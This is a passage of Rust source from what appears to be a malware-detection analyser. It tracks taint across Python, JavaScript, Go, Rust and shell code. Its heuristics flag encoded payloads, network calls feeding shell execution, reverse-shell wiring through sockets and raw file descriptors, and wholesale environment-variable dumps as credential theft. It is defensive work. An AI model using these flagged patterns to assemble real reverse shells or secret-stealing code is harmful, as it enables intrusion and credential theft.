                let end = (f..to).find(|&k| self.punct(k, ",")).unwrap_or(to);
                self.sink(SinkKind::Exec, at, f, end);
            }
        }
    }

    fn go_call(
        &mut self,
        c: &[String],
        first: &str,
        last: &str,
        at: usize,
        from: usize,
        to: usize,
    ) {
        let n = c.len();
        if last == "DecodeString"
            || (last == "NewReader" && matches!(first, "gzip" | "zlib" | "flate" | "lzw" | "bzip2"))
            || (last == "Decode" && c.iter().any(|s| s.contains("Encoding") || s == "hex"))
        {
            self.bits[at] |= DECODE;
        }
        let http = first == "http"
            && matches!(
                last,
                "Get" | "Post" | "PostForm" | "Head" | "NewRequest" | "NewRequestWithContext"
            );
        let dial = first == "net" && last.starts_with("Dial");
        if http || dial || (n >= 2 && last == "Do") {
            self.bits[at] |= DOWNLOAD;
            self.sink(SinkKind::Send, at, from, to);
        }
        let exec = (first == "exec" && matches!(last, "Command" | "CommandContext"))
            || (first == "syscall" && matches!(last, "Exec" | "ForkExec"))
            || (first == "os" && last == "StartProcess");
        if dial {
            self.rev.socket = true;
        }
        if exec && self.shell_str_in(from, to) {
            crate::code::first(&mut self.rev.spawn, at);
        }
        if exec && self.shell_launch(from, to) {
            self.sink(SinkKind::Exec, at, from, to);
            self.shell_strings_in(from, to);
        }
    }

    fn rs_call(&mut self, c: &[String], last: &str, at: usize, paren: usize) {
        let encoded = c.iter().any(|s| {
            matches!(
                s.as_str(),
                "base64"
                    | "hex"
                    | "STANDARD"
                    | "STANDARD_NO_PAD"
                    | "URL_SAFE"
                    | "URL_SAFE_NO_PAD"
                    | "general_purpose"
                    | "BASE64_STANDARD"
                    | "engine"
                    | "data_encoding"
                    | "BASE64"
                    | "BASE64URL"
                    | "HEXLOWER"
                    | "HEXUPPER"
            )
        });
        if (matches!(last, "decode" | "decode_vec" | "decode_to_vec") && encoded)
            || last == "from_hex"
            || (last == "new"
                && c.iter().any(|s| {
                    matches!(
                        s.as_str(),
                        "GzDecoder" | "ZlibDecoder" | "DeflateDecoder" | "Decoder"
                    )
                }))
        {
            self.bits[at] |= DECODE;
        }
        let net = c.iter().any(|s| {
            matches!(
                s.as_str(),
                "reqwest" | "ureq" | "isahc" | "attohttpc" | "minreq" | "surf" | "hyper"
            )
        }) || (c.iter().any(|s| s == "TcpStream") && last == "connect");
        let end = self.stmt_end(paren);
        if net {
            self.bits[at] |= DOWNLOAD;
            self.sink(SinkKind::Send, at, paren + 1, end);
        }
        if c.iter().any(|s| s == "TcpStream") && last == "connect" {
            self.rev.socket = true;
        }
        if last == "new"
            && c.iter().any(|s| s == "Command")
            && self.shell_str_in(paren + 1, paren + 2)
        {
            first(&mut self.rev.spawn, at);
        }
        if matches!(last, "from_raw_fd" | "from_raw_socket")
            || (last == "from" && c.iter().any(|s| s == "Stdio"))
        {
            self.rev.link = true;
        }
        if last == "new" && c.iter().any(|s| s == "Command") && self.shell_launch(paren + 1, end) {
            self.sink(SinkKind::Exec, at, paren + 1, end);
            self.shell_strings_in(paren + 1, end);
        }
    }

    // ------------------------------------------------------------ sources

    fn token_sources(&mut self) {
        for i in 0..self.t.len() {
            let tk = &self.t[i];
            let mut b = 0;
            if matches!(tk.kind, Kind::Str | Kind::Word) && cred_text(&tk.value) {
                b |= CRED;
            }
            if tk.kind == Kind::Str
                && (tk.value.starts_with("data:text/javascript")
                    || tk.value.starts_with("data:application/javascript"))
            {
                b |= DECODE;
            }
            match self.lang {
                Lang::Python => {
                    if tk.kind == Kind::Ident
                        && tk.value == "environ"
                        && i >= 2
                        && self.v(i - 2) == "os"
                        && self.punct(i - 1, ".")
                    {
                        let next = self.v(i + 1);
                        let dump = !matches!(next, "[" | ".")
                            || (next == "."
                                && matches!(self.v(i + 2), "items" | "copy" | "keys" | "values"));
                        if dump {
                            b |= CRED;
                        }
                    }
                    // `[::-1]` reverses a string.
                    if self.punct(i, "[")
                        && ((self.punct(i + 1, "::")
                            && self.punct(i + 2, "-")
                            && self.v(i + 3) == "1")
                            || (self.punct(i + 1, ":")
                                && self.punct(i + 2, ":")
                                && self.punct(i + 3, "-")
                                && self.v(i + 4) == "1"))
                    {
                        b |= DECODE;
                    }
                }
                Lang::Js { .. } => {
                    if tk.kind == Kind::Ident
                        && tk.value == "env"
                        && i >= 2
                        && self.v(i - 2) == "process"
                        && self.punct(i - 1, ".")
                        && !matches!(self.v(i + 1), "." | "[" | "?.")
                    {
                        b |= CRED;
                    }
                }
                Lang::Go => {
                    if tk.kind == Kind::Ident
                        && tk.value == "Environ"
                        && i >= 2
                        && self.v(i - 2) == "os"
                    {
                        b |= CRED;
                    }
                }
                Lang::Rust => {
                    if tk.kind == Kind::Ident
                        && matches!(tk.value.as_ref(), "vars" | "vars_os")
                        && i >= 2
                        && self.v(i - 2) == "env"
                    {
                        b |= CRED;
                    }
                }
                Lang::Shell => {}
            }
            self.bits[i] |= b;
        }
    }

    // ------------------------------------------------------------ names

    fn collect_refs(&mut self) {
        for i in 0..self.t.len() {
            let tk = &self.t[i];
            match tk.kind {
                Kind::Ident if self.lang != Lang::Shell => {
                    let attr = i > 0 && matches!(self.v(i - 1), "." | "?." | "::");
                    let opener = self.encl[i];
                    let in_paren = opener != usize::MAX && self.punct(opener, "(");
                    let in_brace = opener != usize::MAX && self.punct(opener, "{");
                    let after_sep = i > 0 && matches!(self.v(i - 1), "(" | "," | "{");
                    // `f(name=...)` and `{name: ...}` name a parameter or a key.
                    let kwarg = self.lang == Lang::Python
                        && in_paren
                        && after_sep
                        && self.punct(i + 1, "=");
                    let key = matches!(self.lang, Lang::Js { .. })
                        && in_brace
                        && after_sep
                        && self.punct(i + 1, ":");
                    if !attr && !kwarg && !key {
                        let v = tk.value.to_string();
                        let id = self.name_id(&v);
                        self.refs.push((i, id));
                    }
                    // `A.B` reads the attribute a store bound (`stores`).
                    if attr
                        && i >= 2
                        && self.v(i - 1) == "."
                        && self.ident(i - 2)
                        && !(i >= 3 && matches!(self.v(i - 3), "." | "?."))
                    {
                        let v = format!("{}.{}", self.v(i - 2), self.v(i));
                        let id = self.name_id(&v);
                        self.refs.push((i, id));
                    }
                }
                Kind::Word | Kind::Str if self.lang == Lang::Shell => {
                    let v = tk.value.to_string();
                    for name in shell_refs(&v) {
                        let id = self.name_id(name);
                        self.refs.push((i, id));
                    }
                }
                _ => {}
            }
        }
    }

    fn refs_in(&self, from: usize, to: usize) -> (usize, usize) {
        let a = self.refs.partition_point(|r| r.0 < from);
        let b = self.refs.partition_point(|r| r.0 < to);
        (a, b.max(a))
    }

    fn assignments(&mut self) {
        let n = self.t.len();
        let mut i = 0;
        while i < n {
            let assign_op = |a: &Self, k: usize| {
                a.t.get(k).is_some_and(|t| {
                    t.kind == Kind::Punct
                        && matches!(t.value.as_ref(), "=" | ":=" | "+=" | "|=" | "??=" | "||=")
                })
            };
            if !self.ident(i) || !assign_op(self, i + 1) {
                i += 1;
                continue;
            }
            let attr = i > 0 && matches!(self.v(i - 1), "." | "?." | "::");
            let opener = self.encl[i];
            let kwarg = self.lang == Lang::Python
                && i > 0
                && matches!(self.v(i - 1), "(" | ",")
                && opener != usize::MAX
                && self.punct(opener, "(");
            if attr || kwarg {
                i += 1;
                continue;
            }
            let mut lhs = vec![i];
            // Go: `a, b :=`.
            let mut k = i;
            while self.lang == Lang::Go && k >= 2 && self.punct(k - 1, ",") && self.ident(k - 2) {
                k -= 2;
                lhs.push(k);
            }
            let decl = match self.lang {
                Lang::Python => true,
                Lang::Js { .. } => k > 0 && matches!(self.v(k - 1), "let" | "const" | "var"),
                Lang::Go => self.punct(i + 1, ":="),
                Lang::Rust => {
                    k > 0
                        && (self.v(k - 1) == "let"
                            || (self.v(k - 1) == "mut" && k > 1 && self.v(k - 2) == "let"))
                }
                Lang::Shell => true,
            };
            let mut j = i + 2;
            while self.ident(j) && assign_op(self, j + 1) {
                lhs.push(j);
                j += 2;
            }
            let end = self.stmt_end(j);
            let lhs = lhs
                .into_iter()
                .map(|k| {
                    let v = self.v(k).to_string();
                    (k, self.name_id(&v))
                })
                .collect();
            self.assigns.push(Assign {
                seed: 0,
                lhs,
                decl,
                global: false,
                pos: k,
                from: j,
                to: end,
            });
            i = j;
        }
    }

    /// Function scopes: a scope starts at a function body (`{` after a
    /// parameter list or `=>` in JavaScript, after `func` in Go, after `fn`
    /// in Rust; an indented block under `def` or `class` in Python). Shell
    /// variables are global. Parameters are bound in the body's scope.
    fn scopes(&mut self) {
        let n = self.t.len();
        match self.lang {
            Lang::Shell => {}
            Lang::Python => {
                let mut stack: Vec<(usize, u32)> = vec![(0, ROOT)];
                let mut header_def: Option<usize> = None;
                let mut line_start = true;
                let mut last_nl: Option<usize> = None;
                for i in 0..n {
                    let (kind, start) = (self.t[i].kind, self.t[i].start);
                    let top_level = self.encl[i] == usize::MAX;
                    if kind == Kind::Punct && self.t[i].value == "\n" {
                        if top_level {
                            line_start = true;
                            last_nl = Some(start);
                        }
                        self.scope[i] = stack.last().map_or(ROOT, |s| s.1);
                        continue;
                    }
                    if line_start && top_level {
                        line_start = false;
                        let indent = last_nl.map_or(start, |nl| start.saturating_sub(nl + 1));
                        while stack.len() > 1 && stack.last().is_some_and(|s| s.0 > indent) {
                            stack.pop();
                        }
                        let (top_indent, top_scope) = stack.last().copied().unwrap_or((0, ROOT));
                        if indent > top_indent {
                            let scope = if let Some(h) = header_def {
                                let id = u32::try_from(i).unwrap_or(ROOT);
                                self.parent.insert(id, top_scope);
                                self.def_params(h, id);
                                let nt = if self.v(h) == "async" { h + 2 } else { h + 1 };
                                if self.v(h) != "class" && self.ident(nt) {
                                    self.fname.insert(id, nt);
                                }
                                id
                            } else {
                                top_scope
                            };
                            stack.push((indent, scope));
                        }
                        let is_def = matches!(self.v(i), "def" | "class")
                            || (self.v(i) == "async" && self.v(i + 1) == "def");
                        header_def = is_def.then_some(i);
                    }
                    self.scope[i] = stack.last().map_or(ROOT, |s| s.1);
                }
            }
            _ => {
                let mut stack: Vec<(usize, u32)> = Vec::new();
                let mut pending: Option<usize> = None;
                for i in 0..n {
                    while stack.last().is_some_and(|&(close, _)| close < i) {
                        stack.pop();
                    }
                    let cur = stack.last().map_or(ROOT, |s| s.1);
                    self.scope[i] = cur;
                    let tk = &self.t[i];
                    if tk.kind == Kind::Ident
                        && ((self.lang == Lang::Go && tk.value == "func")
                            || (self.lang == Lang::Rust && tk.value == "fn"))
                    {
                        pending = Some(i);
                    }
                    // A JavaScript arrow function with an expression body.
                    if matches!(self.lang, Lang::Js { .. })
                        && tk.kind == Kind::Punct
                        && tk.value == "=>"
                        && !self.punct(i + 1, "{")
                    {
                        let end = self.stmt_end(i + 1);
                        let id = u32::try_from(i).unwrap_or(ROOT);
                        self.parent.insert(id, cur);
                        let p = i.saturating_sub(1);
                        let (pfrom, pto) = if self.punct(p, ")") && self.pair[p] != usize::MAX {
                            (self.pair[p], p)
                        } else {
                            (p, p + 1)
                        };
                        for k in pfrom..pto {
                            if self.ident(k) && !(k > 0 && matches!(self.v(k - 1), "." | ":" | "="))
                            {
                                self.params.push((k, id));
                            }
                        }
                        if end > i + 1 {
                            stack.push((end - 1, id));
                            self.rets.push((id, i + 1, end));
                        }
                        if let Some(nt) = self.arrow_name(i) {
                            self.fname.insert(id, nt);
                        }
                        if self.punct(end, ")") && self.punct(end + 1, "(") {
                            self.iife.insert(id, end + 1);
                        }
                        continue;
                    }
                    if !(tk.kind == Kind::Punct && tk.value == "{") {
                        continue;
                    }
                    let close = self.pair[i];
                    let prev = i.saturating_sub(1);
                    let body = match self.lang {
                        Lang::Js { .. } => {
                            self.punct(prev, "=>")
                                || (self.punct(prev, ")") && {
                                    let o = self.pair[prev];
                                    o != usize::MAX
                                        && o > 0
                                        && !matches!(
                                            self.v(o - 1),
                                            "if" | "for" | "while" | "switch" | "with"
                                        )
                                })
                        }
                        _ => pending.is_some() && !matches!(self.v(prev), "interface" | "struct"),
                    };
                    if !body || close == usize::MAX {
                        continue;
                    }
                    let id = u32::try_from(i).unwrap_or(ROOT);
                    self.parent.insert(id, cur);
                    if let Some(nt) = self.block_fn_name(i, pending) {
                        self.fname.insert(id, nt);
                    }
                    if matches!(self.lang, Lang::Js { .. }) {
                        if self.punct(close + 1, ")") && self.punct(close + 2, "(") {
                            self.iife.insert(id, close + 2);
                        } else if self.punct(close + 1, "(") {
                            self.iife.insert(id, close + 1);
                        }
                    }
                    // Parameters: identifiers inside the parameter lists.
                    let (pfrom, pto) = match self.lang {
                        Lang::Js { .. } => {
                            let p = if self.punct(prev, "=>") {
                                prev.saturating_sub(1)
                            } else {
                                prev
                            };
                            if self.punct(p, ")") && self.pair[p] != usize::MAX {
                                (self.pair[p], p)
                            } else {
                                (p, p + 1)
                            }
                        }
                        _ => (pending.unwrap_or(i), i),
                    };
                    for k in pfrom..pto {
                        if self.ident(k)
                            && !(k > 0 && matches!(self.v(k - 1), "." | "::" | ":" | "="))
                        {
                            self.params.push((k, id));
                        }
                    }
                    pending = None;
                    stack.push((close, id));
                    self.scope[i] = id;
                }
            }
        }
    }

    /// The name an arrow function at `arrow` (`=>`) is assigned to:
    /// `const f = (x) => ...`, `f: async x => ...`.
    fn arrow_name(&self, arrow: usize) -> Option<usize> {
        let p = arrow.checked_sub(1)?;
        let mut start = if self.punct(p, ")") && self.pair[p] != usize::MAX {
            self.pair[p]
        } else {
            p
        };
        if start > 0 && self.v(start - 1) == "async" {
            start -= 1;
        }
        if start >= 2 && self.v(start - 1) == "default" && self.v(start - 2) == "export" {
            return Some(start - 1);
        }
        (start >= 2 && matches!(self.v(start - 1), "=" | ":") && self.ident(start - 2))
            .then(|| start - 2)
    }

    /// The name of the function whose body opens at `brace`.
    fn block_fn_name(&self, brace: usize, pending: Option<usize>) -> Option<usize> {
        match self.lang {
            Lang::Js { .. } => {
                let prev = brace.checked_sub(1)?;
                if self.punct(prev, "=>") {
                    return self.arrow_name(prev);
                }
                let o = self.pair[prev];
                if !self.punct(prev, ")") || o == usize::MAX || o == 0 {
                    return None;
                }
                if self.ident(o - 1) && self.v(o - 1) != "function" {
                    return Some(o - 1);
                }
                // `export default [async] function [*] (`: named `default`.
                let mut d = o - 1;
                while d > 0 && matches!(self.v(d), "function" | "async" | "*") {
                    d -= 1;
                }
                if d > 0 && d < o - 1 && self.v(d) == "default" && self.v(d - 1) == "export" {
                    return Some(d);
                }
                let f = o - 1;
                (f >= 2 && matches!(self.v(f - 1), "=" | ":") && self.ident(f - 2)).then(|| f - 2)
            }
            Lang::Go => {
                let p = pending?;
                if self.ident(p + 1) {
                    Some(p + 1)
                } else if self.punct(p + 1, "(") && self.pair[p + 1] != usize::MAX {
                    let r = self.pair[p + 1] + 1;
                    self.ident(r).then_some(r)
                } else {
                    None
                }
            }
            Lang::Rust => pending.filter(|&p| self.ident(p + 1)).map(|p| p + 1),
            _ => None,
        }
    }

    /// `return` expressions, by scope (arrow expression bodies are added
    /// where their scope is made).
    fn returns(&mut self) {
        for k in 0..self.t.len() {
            if self.t[k].kind == Kind::Ident && self.v(k) == "return" {
                let end = self.stmt_end(k + 1);
                self.rets.push((self.scope[k], k + 1, end));
            }
        }
    }

    /// Stores that do not bind a plain name: attributes (`self.p = v` binds
    /// `self.p` at the top level), subscripts and container methods (`d[k] =
    /// v`, `xs.append(v)` taint `d`, `xs`), loop and context targets (`for x
    /// in v`, `for (const x of v)`, `with v as x`, comprehensions).
    fn stores(&mut self) {
        let n = self.t.len();
        let js = matches!(self.lang, Lang::Js { .. });
        for e in 0..n {
            // `BASE.attr = v`, `BASE[k] = v`, `BASE.a[k].b = v`.
            let store = e >= 1
                && self.t[e].kind == Kind::Punct
                && matches!(self.v(e), "=" | "+=" | "|=" | "??=" | "||=")
                && (self.punct(e - 1, "]")
                    || (self.ident(e - 1) && e >= 2 && matches!(self.v(e - 2), "." | "?.")));
            if store {
                let mut k = e - 1;
                let mut steps = 0usize;
                loop {
                    if self.punct(k, "]") && self.pair[k] != usize::MAX && self.pair[k] > 0 {
                        k = self.pair[k] - 1;
                    } else if self.ident(k) && k >= 2 && matches!(self.v(k - 1), "." | "?.") {
                        k -= 2;
                    } else {
                        break;
                    }
                    steps += 1;
                }
                if self.ident(k) && steps > 0 && !(k > 0 && matches!(self.v(k - 1), "." | "?.")) {
                    // `A.B...` binds the first attribute, `A[...]` the base:
                    // `g.cmd.Env = x` is not `g.url`.
                    let attr = self.punct(k + 1, ".") && self.ident(k + 2);
                    let name = if attr {
                        format!("{}.{}", self.v(k), self.v(k + 2))
                    } else {
                        self.v(k).to_string()
                    };
                    if !is_environment(&name) {
                        let id = self.name_id(&name);
                        let end = self.stmt_end(e + 1);
                        self.assigns.push(Assign {
                            seed: 0,
                            lhs: vec![(k, id)],
                            decl: false,
                            global: attr,
                            pos: k,
                            from: e + 1,
                            to: end,
                        });
                    }
                }
            }
            // `xs.append(v)`, `self.xs.push(v)`, `m.set(k, v)`.
            if self.punct(e, "(")
                && e >= 3
                && self.ident(e - 1)
                && matches!(
                    self.v(e - 1),
                    "append"
                        | "extend"
                        | "insert"
                        | "add"
                        | "update"
                        | "push"
                        | "unshift"
                        | "set"
                        | "setdefault"
                        | "appendleft"
                        | "put"
                        | "concat"
                )
                && self.punct(e - 2, ".")
                && self.ident(e - 3)
                && self.pair[e] != usize::MAX
            {
                let b = e - 3;
                let (base, name, global) = if b >= 2
                    && self.punct(b - 1, ".")
                    && self.ident(b - 2)
                    && !(b >= 3 && matches!(self.v(b - 3), "." | "?."))
                {
                    (b - 2, format!("{}.{}", self.v(b - 2), self.v(b)), true)
                } else if b > 0 && matches!(self.v(b - 1), "." | "?.") {
                    continue;
                } else {
                    (b, self.v(b).to_string(), false)
                };
                if is_environment(&name) {
                    continue;
                }
                let id = self.name_id(&name);
                self.assigns.push(Assign {
                    seed: 0,
                    lhs: vec![(base, id)],
                    decl: false,
                    global,
                    pos: base,
                    from: e + 1,
                    to: self.pair[e],
                });
            }
            // Loop and context targets.
            let kw = self.v(e).to_string();
            if self.t[e].kind == Kind::Ident && kw == "for" {
                let js_for = js && self.punct(e + 1, "(");
                let mut k = if js_for { e + 2 } else { e + 1 };
                let decl = !js || matches!(self.v(k), "const" | "let" | "var");
                if js && matches!(self.v(k), "const" | "let" | "var") {
                    k += 1;
                }
                let mut lhs = Vec::new();
                while k < n && !matches!(self.v(k), "in" | "of") && lhs.len() < 16 {
                    if self.ident(k) && !(k > 0 && matches!(self.v(k - 1), "." | "?.")) {
                        lhs.push(k);
                    } else if !matches!(
                        self.v(k),
                        "," | "(" | ")" | "[" | "]" | "{" | "}" | "mut" | "&"
                    ) {
                        break;
                    }
                    k += 1;
                }
                if lhs.is_empty() || !matches!(self.v(k), "in" | "of") {
                    continue;
                }
                let lvl = self.encl[k];
                let mut end = k + 1;
                while end < n {
                    if js_for && self.pair[e + 1] != usize::MAX {
                        end = self.pair[e + 1];
                        break;
                    }
                    let v = self.v(end);
                    if (self.encl[end] == lvl && matches!(v, ":" | "if" | "for" | "{" | "\n" | ";"))
                        || (lvl != usize::MAX && end == self.pair[lvl])
                    {
                        break;
                    }
                    end += 1;
                }
                // A comprehension's element comes before its `for`.
                let comp = self.lang == Lang::Python && lvl != usize::MAX && self.encl[e] == lvl;
                let pos = if comp { lvl } else { lhs[0] };
                let mut named = Vec::with_capacity(lhs.len());
                for t in lhs {
                    let v = self.v(t).to_string();
                    named.push((t, self.name_id(&v)));
                }
                let lhs = named;
                self.assigns.push(Assign {
                    seed: 0,
                    lhs,
                    decl,
                    global: false,
                    pos,
                    from: k + 1,
                    to: end,
                });
            }
            if self.lang == Lang::Python && self.t[e].kind == Kind::Ident && kw == "with" {
                let lvl = self.encl[e];
                let mut k = e + 1;
                while k < n && !(self.encl[k] == lvl && matches!(self.v(k), "as" | ":" | "\n")) {
                    k += 1;
                }
                if self.v(k) == "as" && self.ident(k + 1) {
                    let v = self.v(k + 1).to_string();
                    let id = self.name_id(&v);
                    self.assigns.push(Assign {
                        seed: 0,
                        lhs: vec![(k + 1, id)],
                        decl: true,
                        global: false,
                        pos: k + 1,
                        from: e + 1,
                        to: k,
                    });
                }
            }
        }
    }

    /// The slot of `name` from `module`, shared by every use of the pair.
    fn slot(&mut self, module: &str, name: &str) -> u32 {
        let key = (module.to_string(), name.to_string());
        if let Some(&s) = self.slot_of.get(&key) {
            return s;
        }
        let s = self.next_slot.min(LAST_SLOT);
        if self.next_slot <= LAST_SLOT {
            self.next_slot += 1;
        }
        self.slot_of.insert(key, s);
        self.sig.imports.push(Import {
            slot: s,
            module: module.to_string(),
            name: name.to_string(),
        });
        s
    }

    /// Binds the local name at `tok` to `name` of `module`.
    fn bind_import(&mut self, tok: usize, module: &str, name: &str) {
        let s = self.slot(module, name);
        let v = self.v(tok).to_string();
        let id = self.name_id(&v);
        self.assigns.push(Assign {
            lhs: vec![(tok, id)],
            decl: true,
            global: false,
            pos: tok,
            from: tok,
            to: tok,
            seed: 1 << s,
        });
    }

    fn stmt_start(&self, i: usize) -> bool {
        i == 0 || matches!(self.v(i - 1), "\n" | ";" | "}") || self.t[i].nl
    }

    /// Python and JavaScript imports from other modules (D0-OBF-005).
    fn imports(&mut self) {
        let n = self.t.len();
        let py = self.lang == Lang::Python;
        let js = matches!(self.lang, Lang::Js { .. });
        if !(py || js) {
            return;
        }
        // A local module: a relative or absolute path, or a `file:` URL.
        let relative = |s: &str| {
            s == "." || s == ".." || s.starts_with("./") || s.starts_with("../") || {
                let b = s.as_bytes();
                (b.first() == Some(&b'/') && b.get(1) != Some(&b'/')) || s.starts_with("file:")
            }
        };
        for i in 0..n {
            if !self.ident(i) {
                continue;
            }
            let kw = self.v(i).to_string();
            if py && kw == "from" && self.stmt_start(i) {
                let mut k = i + 1;
                let mut module = String::new();
                while k < n
                    && module.len() < 512
                    && self.v(k) != "import"
                    && (self.ident(k) || self.v(k).bytes().all(|b| b == b'.'))
                    && !self.v(k).is_empty()
                {
                    module.push_str(self.v(k));
                    k += 1;
                }
                if self.v(k) != "import" || module.is_empty() {
                    continue;
                }
                k += 1;
                if self.punct(k, "*") {
                    self.sig.star.push(module);
                    continue;
                }
                if self.punct(k, "(") {
                    k += 1;
                }
                while self.punct(k, "\n") {
                    k += 1;
                }
                while k < n && self.ident(k) {
                    let name = self.v(k).to_string();
                    let local = if self.v(k + 1) == "as" && self.ident(k + 2) {
                        k + 2
                    } else {
                        k
                    };
                    self.bind_import(local, &module, &name);
                    k = local + 1;
                    while self.punct(k, "\n") {
                        k += 1;
                    }
                    if !self.punct(k, ",") {
                        break;
                    }
                    k += 1;
                    while self.punct(k, "\n") {
                        k += 1;
                    }
                }
            } else if py && kw == "import" && self.stmt_start(i) {
                // `import m`, `import a.b as m`: a module object.
                let mut k = i + 1;
                let mut module = String::new();
                while k < n
                    && (self.ident(k) || self.punct(k, "."))
                    && self.v(k) != "as"
                    && module.len() < 512
                {
                    module.push_str(self.v(k));
                    k += 1;
                }
                let alias = if self.v(k) == "as" && self.ident(k + 1) {
                    Some(k + 1)
                } else if !module.contains('.') && self.ident(i + 1) {
                    Some(i + 1)
                } else {
                    None
                };
                if let Some(a) = alias {
                    self.aliases.push((self.v(a).to_string(), a, module));
                }
            } else if js && kw == "import" && self.stmt_start(i) && !self.punct(i + 1, "(") {
                let mut k = i + 1;
                let mut default = None;
                let mut star = None;
                let mut names: Vec<(String, usize)> = Vec::new();
                if self.ident(k) && self.v(k) != "from" {
                    default = Some(k);
                    k += 1;
                    if self.punct(k, ",") {
                        k += 1;
                    }
                }
                if self.punct(k, "*") && self.v(k + 1) == "as" && self.ident(k + 2) {
                    star = Some(k + 2);
                    k += 3;
                }
                if self.punct(k, "{") && self.pair[k] != usize::MAX {
                    let c = self.pair[k];
                    let mut j = k + 1;
                    while j < c {
                        if self.ident(j) {
                            let local = if self.v(j + 1) == "as" && self.ident(j + 2) {
                                j + 2
                            } else {
                                j
                            };
                            names.push((self.v(j).to_string(), local));
                            j = local + 1;
                        } else {
                            j += 1;
                        }
                    }
                    k = c + 1;
                }
                if self.v(k) != "from" || self.t.get(k + 1).is_none_or(|t| t.kind != Kind::Str) {
                    continue;
                }
                let spec = self.v(k + 1).to_string();
                if !relative(&spec) {
                    continue;
                }
                if let Some(d) = default {
                    self.bind_import(d, &spec, "default");
                }
                for (name, local) in names {
                    self.bind_import(local, &spec, &name);
                }
                if let Some(a) = star {
                    self.aliases.push((self.v(a).to_string(), a, spec));
                }
            } else if js && kw == "export" && self.stmt_start(i) {
                // `export * from './m'`, `export { a as b } from './m'`.
                if self.punct(i + 1, "*")
                    && self.v(i + 2) == "from"
                    && self.t.get(i + 3).is_some_and(|t| t.kind == Kind::Str)
                {
                    let spec = self.v(i + 3).to_string();
                    if relative(&spec) {
                        self.sig.star.push(spec);
                    }
                    continue;
                }
                if self.v(i + 1) == "default" {
                    // `export default <expression>`: a binding named
                    // `default` (functions and classes have their own path).
                    let k = i + 2;
                    let decl = matches!(self.v(k), "function" | "class")
                        || (self.v(k) == "async" && self.v(k + 1) == "function");
                    if !decl && k < self.t.len() {
                        let id = self.name_id("default");
                        let to = self.stmt_end(k).max(k + 1).min(self.t.len());
                        self.assigns.push(Assign {
                            lhs: vec![(i + 1, id)],
                            decl: true,
                            global: true,
                            pos: i + 1,
                            from: k,
                            to,
                            seed: 0,
                        });
                    }
                    continue;
                }
                if !self.punct(i + 1, "{") || self.pair[i + 1] == usize::MAX {
                    continue;
                }
                let c = self.pair[i + 1];
                if self.v(c + 1) != "from" || self.t.get(c + 2).is_none_or(|t| t.kind != Kind::Str)
                {
                    continue;
                }
                let spec = self.v(c + 2).to_string();
                if !relative(&spec) {
                    continue;
                }
                let mut j = i + 2;
                while j < c {
                    if self.ident(j) {
                        let local = if self.v(j + 1) == "as" && self.ident(j + 2) {
                            j + 2
                        } else {
                            j
                        };
                        let name = self.v(j).to_string();
                        self.bind_import(local, &spec, &name);
                        j = local + 1;
                    } else {
                        j += 1;
                    }
                }
            } else if js
                && kw == "require"
                && self.punct(i + 1, "(")
                && self.t.get(i + 2).is_some_and(|t| t.kind == Kind::Str)
                && self.punct(i + 3, ")")
            {
                let spec = self.v(i + 2).to_string();
                if !relative(&spec) {
                    continue;
                }
                if self.punct(i + 4, ".") && self.ident(i + 5) {
                    // `require('./m').x`: the value lands on `x`.
                    let name = self.v(i + 5).to_string();
                    let s = self.slot(&spec, &name);
                    self.bits[i + 5] |= 1 << s;
                } else if i >= 3
                    && self.punct(i - 1, "=")
                    && self.ident(i - 2)
                    && self.punct(i - 3, ".")
                {
                    // `module.exports = require('./a')`, `o.p = require(...)`:
                    // the module object is the value of the assignment.
                    let s = self.slot(&spec, "*");
                    self.bits[i] |= 1 << s;
                } else if i >= 2 && self.punct(i - 1, "=") && self.ident(i - 2) {
                    // The whole module, and its names through `m.x`.
                    self.bind_import(i - 2, &spec, "*");
                    self.aliases.push((self.v(i - 2).to_string(), i - 2, spec));
                } else if i >= 2
                    && self.punct(i - 1, "=")
                    && self.punct(i - 2, "}")
                    && self.pair[i - 2] != usize::MAX
                {
                    let o = self.pair[i - 2];
                    let mut j = o + 1;
                    while j < i - 2 {
                        if self.ident(j) {
                            let local = if self.punct(j + 1, ":") && self.ident(j + 2) {
                                j + 2
                            } else {
                                j
                            };
                            let name = self.v(j).to_string();
                            self.bind_import(local, &spec, &name);
                            j = local + 1;
                        } else {
                            j += 1;
                        }
                    }
                }
            }
        }
    }

    /// `m.x` where `m` is a module object: a binding of `m.x` to that name's
    /// slot, at the alias (run after `collect_refs`).
    fn module_attrs(&mut self) {
        // Names a star import may have brought, as used by code-execution
        // sinks: each gets a slot per star module.
        if !self.sig.star.is_empty() {
            let star = self.sig.star.clone();
            let ranges: Vec<(usize, usize)> = self
                .sinks
                .iter()
                .filter(|s| s.kind == SinkKind::Exec)
                .map(|s| (s.from, s.to))
                .collect();
            let mut seen = std::collections::HashSet::new();
            for (from, to) in ranges {
                let (ra, rb) = self.refs_in(from, to);
                for r in ra..rb {
                    let (tok, id) = self.refs[r];
                    let v = self.v(tok).to_string();
                    if v.contains('.') || !seen.insert(id) {
                        continue;
                    }
                    for m in &star {
                        let s = self.slot(m, &v);
                        self.assigns.push(Assign {
                            lhs: vec![(tok, id)],
                            decl: false,
                            global: true,
                            pos: 0,
                            from: 0,
                            to: 0,
                            seed: 1 << s,
                        });
                    }
                }
            }
        }
        if self.aliases.is_empty() {
            return;
        }
        // `m["x"]` gives `x`; `m[k]` may give any name (`?`).
        let aliases = self.aliases.clone();
        for t in 0..self.t.len() {
            if !(self.ident(t) && self.punct(t + 1, "[")) || (t > 0 && self.punct(t - 1, ".")) {
                continue;
            }
            let Some((_, _, module)) = aliases.iter().find(|(al, _, _)| al == self.v(t)) else {
                continue;
            };
            let close = self.pair[t + 1];
            let literal = self.t.get(t + 2).is_some_and(|k| k.kind == Kind::Str) && close == t + 3;
            let name = if literal {
                self.v(t + 2).to_string()
            } else {
                "?".to_string()
            };
            let s = self.slot(module, &name);
            self.bits[t + 1] |= 1 << s;
        }
        let mut rev = vec![String::new(); self.names.len()];
        for (s, &id) in &self.names {
            if let Some(slot) = rev.get_mut(id as usize) {
                slot.clone_from(s);
            }
        }
        let mut done = std::collections::HashSet::new();
        let refs = self.refs.clone();
        for (_, id) in refs {
            let Some((a, b)) = rev.get(id as usize).and_then(|n| n.split_once('.')) else {
                continue;
            };
            let Some((_, tok, module)) = self.aliases.iter().find(|(al, _, _)| al == a).cloned()
            else {
                continue;
            };
            if !done.insert(id) {
                continue;
            }
            let s = self.slot(&module, b);
            self.assigns.push(Assign {
                lhs: vec![(tok, id)],
                decl: false,
                global: true,
                pos: tok,
                from: tok,
                to: tok,
                seed: 1 << s,
            });
        }
    }

    /// Python: the parameters of the `def` whose line starts at `h`.
